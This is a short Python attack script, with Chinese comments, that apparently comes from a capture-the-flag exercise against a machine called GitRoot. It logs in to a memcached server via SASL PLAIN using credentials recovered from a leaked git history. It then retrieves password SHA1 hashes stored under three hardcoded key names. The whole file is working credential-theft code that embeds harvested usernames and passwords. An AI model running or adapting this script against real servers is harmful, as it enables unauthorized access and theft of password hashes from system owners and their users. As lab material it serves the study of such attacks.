#!/usr/bin/env python3
"""以 SASL 二進位協定 dump GitRoot memcached 的密碼雜湊。

memcached 1.5.x 強制 SASL 認證且停用 cachedump，因此無法列舉 key。
key 名稱來自對外暴露的 /.git 還原出的檔案
（pablo_S3cret_P@ss / beth_S3cret_P@ss / jen_S3cret_P@ss），其值為密碼的 SHA1 雜湊。

SASL 憑證（pablo@gitroot / ihjedpvqfe）取自 repo.gitroot.vuln 的 git 歷史。

用法：python3 memcached_dump.py <host> [port]
"""
import socket
import struct
import sys

USER = "pablo@gitroot"
PW = "ihjedpvqfe"
KEYS = ["pablo_S3cret_P@ss", "beth_S3cret_P@ss", "jen_S3cret_P@ss"]


def pack(op, key=b"", val=b"", extra=b""):
    # 組出 memcached 二進位協定的封包：magic 0x80（request）＋表頭＋內容
    return struct.pack(">BBHBBHIIQ", 0x80, op, len(key), len(extra), 0, 0,
                       len(key) + len(val) + len(extra), 0, 0) + extra + key + val


def main():
    host = sys.argv[1] if len(sys.argv) > 1 else "192.168.122.243"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 11211

    s = socket.socket()
    s.settimeout(5)
    s.connect((host, port))

    def recvn(n):
        b = b""
        while len(b) < n:
            d = s.recv(n - len(b))
            if not d:
                raise EOFError
            b += d
        return b

    def resp():
        # 讀 24 bytes 表頭，解析出 body 長度後讀 body，回傳 (狀態碼, 值)
        hdr = recvn(24)
        _, _, keylen, extlen, _, status, bodylen, _, _ = struct.unpack(">BBHBBHIIQ", hdr)
        body = recvn(bodylen) if bodylen else b""
        return status, body[extlen + keylen:]

    # SASL PLAIN 認證（opcode 0x21）
    s.sendall(pack(0x21, b"PLAIN", b"\x00" + USER.encode() + b"\x00" + PW.encode()))
    status, _ = resp()
    if status != 0:
        print("[!] SASL 認證失敗")
        sys.exit(1)

    # 逐一 get（opcode 0x00）取回每個 key 的 SHA1 雜湊
    for key in KEYS:
        s.sendall(pack(0x00, key.encode()))
        status, val = resp()
        if status == 0:
            print(f"{key} => {val.decode(errors='replace')}")
        else:
            print(f"{key} => <找不到>")
    s.close()


if __name__ == "__main__":
    main()
